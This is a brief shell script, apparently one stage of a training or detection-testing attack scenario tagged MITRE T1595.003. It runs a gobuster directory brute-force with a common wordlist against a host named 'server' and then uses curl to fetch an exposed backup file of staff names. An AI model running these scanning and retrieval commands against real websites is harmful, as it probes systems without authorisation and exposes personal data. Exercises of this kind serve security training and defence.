# Attack 2: Attack on the website (T1595.003)
# Asks the website for 4,600 common names, in case somebody forgot a page there. It finds an
# old backup with the names of the staff.
set -x
gobuster dir --quiet --no-progress --no-color -t 10 -u http://server/ -w /usr/share/dirb/wordlists/common.txt
curl -s http://server/backup/staff.txt
